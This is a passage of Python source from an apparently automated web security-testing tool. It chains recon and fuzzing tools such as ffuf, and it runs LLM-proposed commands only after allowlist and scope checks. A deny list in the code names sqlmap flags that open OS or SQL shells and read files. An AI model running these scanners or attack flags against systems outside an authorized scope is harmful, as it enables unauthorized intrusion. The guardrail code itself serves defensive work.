    lines: list[str] = []
    structured: list[dict] = []
    text = raw
    if out_file and os.path.exists(out_file):
        try:
            with open(out_file, "r") as f:
                text = f.read()
        except Exception:
            pass
    if not text:
        return [], []
    if tool.emits == "jsonl":
        for ln in text.splitlines():
            ln = ln.strip()
            if not ln:
                continue
            try:
                obj = json.loads(ln)
                structured.append(obj)
                # most projectdiscovery tools expose a "url" / "host" field
                for key in ("url", "matched-at", "host", "input"):
                    if key in obj and isinstance(obj[key], str):
                        lines.append(obj[key])
                        break
            except Exception:
                lines.append(ln)
    elif tool.emits == "json":
        try:
            obj = json.loads(text)
            if isinstance(obj, list):
                structured = obj
                lines = [str(x.get("url", x) if isinstance(x, dict) else x) for x in obj]
            elif isinstance(obj, dict):
                structured = [obj]
                # ffuf shape
                res = obj.get("results") or []
                lines = [r.get("url", "") for r in res if r.get("url")]
            else:
                lines = [str(obj)]
        except Exception:
            lines = [l for l in text.splitlines() if l.strip()]
    else:
        lines = [l for l in text.splitlines() if l.strip()]
    return lines, structured


def _run_stage(stage: Stage, feed: list[str], timeout: int) -> dict:
    tool = _CATALOG.get(stage.tool)
    if tool is None:
        return {"tool": stage.tool, "rc": -1, "error": "unknown tool",
                "lines": [], "structured": [], "elapsed_ms": 0}
    if not shutil.which(tool.bin):
        return {"tool": stage.tool, "rc": -1, "error": f"not installed ({tool.install_hint})",
                "lines": [], "structured": [], "elapsed_ms": 0}

    out_file: Optional[str] = None
    if tool.output_flag:
        out_fd, out_file = tempfile.mkstemp(prefix=f"{tool.name}-", suffix=".out")
        os.close(out_fd)

    cmd = _build_cmd(tool, stage.extra_flags, stage.arg, out_file)
    stdin_data = "\n".join(feed) + "\n" if (tool.takes == "stdin" and feed) else None

    t0 = time.perf_counter()
    try:
        p = subprocess.run(cmd, input=stdin_data, capture_output=True,
                           text=True, timeout=timeout)
        elapsed = int((time.perf_counter() - t0) * 1000)
        raw = p.stdout if p.stdout else ""
        lines, structured = _parse_output(tool, raw, out_file)
        stage_res = {
            "tool": stage.tool, "cmd": cmd, "rc": p.returncode,
            "lines": lines, "structured": structured,
            "stderr": (p.stderr or "")[:1000], "elapsed_ms": elapsed,
        }
    except subprocess.TimeoutExpired:
        stage_res = {"tool": stage.tool, "cmd": cmd, "rc": -1,
                     "lines": [], "structured": [],
                     "error": f"timeout after {timeout}s", "elapsed_ms": timeout * 1000}
    except Exception as e:
        stage_res = {"tool": stage.tool, "cmd": cmd, "rc": -1,
                     "lines": [], "structured": [], "error": str(e),
                     "elapsed_ms": int((time.perf_counter() - t0) * 1000)}
    finally:
        if out_file:
            try:
                os.unlink(out_file)
            except Exception:
                pass
    return stage_res


def run_chain(vuln_class: str, seed: str, *, timeout_per_stage: int = 180,
              stages: Optional[list[Stage]] = None,
              feed: Optional[list[str]] = None) -> ChainResult:
    """Run the named chain for a vuln class, piping each stage's output lines
    into the next stage's stdin (or arg when the tool takes an arg).

    `seed` is the starting input — usually a bare domain or URL — placed as the
    first stage's `arg` if it takes one, otherwise as stdin feed.
    """
    resolved = _CHAIN_ALIASES.get(vuln_class, vuln_class)
    chain = stages if stages is not None else CHAINS.get(resolved)
    if not chain:
        return ChainResult(chain=[], stages=[], ok=False,
                           error=f"no chain registered for '{vuln_class}'")

    results: list[dict] = []
    current_feed: list[str] = list(feed) if feed else [seed]
    all_ok = True

    for i, stage in enumerate(chain):
        tool = _CATALOG.get(stage.tool)
        # for the first stage, if the tool takes an arg, use the seed
        if i == 0 and tool and tool.takes == "arg" and not stage.arg:
            stage = Stage(stage.tool, stage.extra_flags, arg=seed)
            current_feed = []
        elif tool and tool.takes == "arg" and not stage.arg:
            # downstream tool that needs an arg — use first available line as the arg
            if current_feed:
                stage = Stage(stage.tool, stage.extra_flags, arg=current_feed[0])

        res = _run_stage(stage, current_feed, timeout_per_stage)
        results.append(res)
        if res.get("error") and not res.get("lines"):
            all_ok = False
            # don't short-circuit: later stages may still run if they take an arg
            current_feed = []
        else:
            current_feed = list(res.get("lines") or [])

    # collect last-stage structured as the chain's findings
    last_structured = results[-1].get("structured", []) if results else []
    return ChainResult(
        chain=[s.tool for s in chain],
        stages=results,
        output_lines=current_feed,
        structured=last_structured,
        ok=all_ok,
        error="" if all_ok else "one or more stages failed",
    )


# ----- planner ---------------------------------------------------------------

@dataclass
class PlannedRun:
    vuln_class: str
    chain: list[str]                # catalog names, in order
    available: bool                 # all tools installed
    missing: list[str]              # tools missing on PATH
    notes: str = ""


DIRECTORIES_WORDLIST = "config/payloads/directories.txt"


def build_content_discovery_commands(base_url: str,
                                     wordlist: str = DIRECTORIES_WORDLIST) -> dict[str, list[str]]:
    """ffuf hidden-content discovery using the bundled high-signal directory wordlist.

    Rate-limited and non-recursive; output is parsed by `_parse_output` (ffuf shape).
    The returned argv passes `sanitize_cli_argv` (allowlisted `ffuf`, in-scope `-u`,
    no `-o`/pipes), so it runs only through the gated, scope-checked exec path.
    """
    u = (base_url or "").rstrip("/") + "/FUZZ"
    return {
        "ffuf_content_discovery": [
            "ffuf", "-u", u, "-w", wordlist,
            "-mc", "200,204,301,302,307,401,403",
            "-ac", "-t", "20", "-rate", "50", "-s",
        ],
    }


def plan_for(vuln_class: str) -> PlannedRun:
    resolved = _CHAIN_ALIASES.get(vuln_class, vuln_class)
    stages = CHAINS.get(resolved) or []
    names = [s.tool for s in stages]
    missing = [n for n in names if not is_available(n)]
    return PlannedRun(
        vuln_class=vuln_class,
        chain=names,
        available=(not missing and bool(names)),
        missing=missing,
        notes="no chain registered" if not stages else "",
    )


def install_plan_for(vuln_class: str) -> dict:
    """Return missing tools and concrete install commands for a vulnerability class."""
    plan = plan_for(vuln_class)
    hints: list[dict] = []
    for name in plan.missing:
        t = _CATALOG.get(name)
        hints.append({
            "name": name,
            "install_hint": t.install_hint if t else "",
            "purpose": t.purpose if t else "",
        })
    return {
        "vuln_class": vuln_class,
        "chain": plan.chain,
        "available": plan.available,
        "missing": plan.missing,
        "install_plans": hints,
    }


def preferred_tool(vuln_class: str) -> Optional[CliTool]:
    """Return the best available scan-tier tool for a vuln class (highest
    specificity first). Used by Strategy to pick 'the right tool' at escalation
    time."""
    candidates = available_for_class(vuln_class)
    order = {"exploit": 0, "scan": 1, "fuzz": 2, "probe": 3, "discover": 4,
             "auth": 1}
    candidates.sort(key=lambda t: order.get(t.purpose, 99))
    return candidates[0] if candidates else None


# ----- high-level convenience ------------------------------------------------

def summarize(result: ChainResult) -> dict:
    """Compact summary for logging/memory."""
    return {
        "chain": result.chain,
        "stages": [{"tool": s["tool"], "rc": s.get("rc"),
                    "lines": len(s.get("lines") or []),
                    "structured": len(s.get("structured") or []),
                    "elapsed_ms": s.get("elapsed_ms"),
                    "error": s.get("error", "")} for s in result.stages],
        "final_lines": len(result.output_lines),
        "findings": len(result.structured),
        "ok": result.ok,
    }


# ----- LLM-planned, strictly allowlisted & scope-gated CLI execution ---------

ALLOWED_CLI_BINARIES: frozenset[str] = frozenset(
    {t.bin for t in _CATALOG.values()}
    | {"curl", "openssl", "dig", "host", "nslookup"}
)

_SHELL_META_CHARS = ("|", ";", "&", "`", "$(", "${", ">", "<", "\n", "\r")
_FORBIDDEN_FLAGS = frozenset({
    "--os-shell", "--os-pwn", "--os-cmd", "--sql-shell", "--file-read",
    "--file-write", "--file-dest", "--headless", "-o", "--output", "-O",
    "--remote-name", "--dump-header", "-D", "-K", "--config",
})
_HOST_TAKING_BINS = frozenset({"subfinder", "amass", "dig", "host", "nslookup"})


def sanitize_cli_argv(argv: Any, scope: Any) -> tuple[bool, list[str], str]:
    """Validate an LLM-proposed CLI command argv against strict binary allowlists,
    flag safety rules, and `core.scope.Scope` target containment."""
    if not isinstance(argv, (list, tuple)) or not argv:
        return False, [], "empty or non-list argv"
    parts = [str(x).strip() for x in argv if str(x).strip()]
    if not parts:
        return False, [], "empty argv"

    bin_name = os.path.basename(parts[0])
    if bin_name not in ALLOWED_CLI_BINARIES:
        return False, [], f"binary '{bin_name}' is not in ALLOWED_CLI_BINARIES"
    parts[0] = bin_name

    from urllib.parse import urlparse

    has_in_scope_target = False
    for idx, tok in enumerate(parts[1:], 1):
        if any(mc in tok for mc in _SHELL_META_CHARS):
            return False, [], f"forbidden shell metacharacter in arg: {tok!r}"
        flag_head = tok.split("=", 1)[0]
        if flag_head in _FORBIDDEN_FLAGS:
            return False, [], f"forbidden CLI flag: {flag_head}"
        if (tok.startswith("@") or tok.startswith("file://")) and bin_name == "curl":
            return False, [], f"forbidden file-read arg: {tok!r}"

        if tok.startswith(("http://", "https://", "ws://", "wss://")):
            if scope is not None:
                try:
                    scope.check(tok)
                except Exception as exc:
                    return False, [], f"out-of-scope URL {tok!r}: {exc}"
            has_in_scope_target = True
        elif ":" in tok and not tok.startswith("-") and bin_name == "openssl":
            host_only = tok.split(":", 1)[0]
            if scope is not None and not scope.allowed(host_only):
                return False, [], f"out-of-scope host {host_only!r}"
            has_in_scope_target = True
        elif not tok.startswith("-") and "." in tok and "/" not in tok:
            prev = parts[idx - 1] if idx > 0 else ""
            if bin_name in _HOST_TAKING_BINS or prev in ("-d", "-u", "-h"):
                if scope is not None and scope.allowed(tok):
                    has_in_scope_target = True
                elif scope is not None and prev in ("-d", "-u") and not scope.allowed(tok):
                    return False, [], f"out-of-scope host {tok!r}"

    if not has_in_scope_target:
        return False, [], "command lacks an in-scope target URL or host"
    return True, parts, "ok"


def llm_plan_cli_commands(
    llm,
    scope: Any,
    base_url: str,
    *,
    surface: dict[str, Any] | None = None,
    categories: list[str] | None = None,
    max_commands: int = 3,
) -> list[dict[str, Any]]:
    """Ask the LLM to choose safe, targeted CLI diagnostic commands from `ALLOWED_CLI_BINARIES`,
    returning only commands that pass `sanitize_cli_argv(argv, scope)`."""
    if not llm or not getattr(llm, "available", lambda: False)() or not base_url:
        return []
    avail_tools = [t.name for t in _CATALOG.values() if is_available(t.name)]
    installable = [t.name for t in _CATALOG.values() if not is_available(t.name)]
    system = (
        "You are an authorized AppSec researcher selecting focused diagnostic CLI commands.\n"
        f"Allowed binaries ONLY: {sorted(ALLOWED_CLI_BINARIES)}.\n"
        f"Currently installed tools: {avail_tools}; installable tools: {installable}.\n"
        f"Target MUST stay strictly under base_url={base_url!r}. Never use shell pipes, redirects, or -o output flags.\n"
        "For hidden-content discovery, use: ffuf -u <base>/FUZZ -w config/payloads/directories.txt -mc 200,301,302,401,403 -ac -s.\n"
        'Respond ONLY with JSON: {"commands":[{"tool":"httpx","argv":["httpx","-u","...","-silent","-json"],"category":"recon","reason":"..."}]}'
    )
    prompt = json.dumps({
        "base_url": base_url,
        "uncovered_categories": list(categories or [])[:8],
        "tech_profile": (surface or {}).get("tech_profile") or {},
        "sample_endpoints": [
            t.get("url_template")
            for t in ((surface or {}).get("top_targets") or [])[:8]
            if isinstance(t, dict) and t.get("url_template")
        ],
    })
    res = llm.json(system, prompt, max_tokens=900)
    if not isinstance(res, dict):
        return []
    planned: list[dict[str, Any]] = []
    for item in (res.get("commands") or [])[: max(1, int(max_commands))]:
        if not isinstance(item, dict):
            continue
        ok, clean_argv, why = sanitize_cli_argv(item.get("argv"), scope)
        if not ok:
            continue
        planned.append({
            "tool": clean_argv[0],
            "argv": clean_argv,
            "category": str(item.get("category") or "recon").strip().lower(),
            "reason": str(item.get("reason") or "LLM-planned CLI probe").strip()[:200],
        })
    return planned

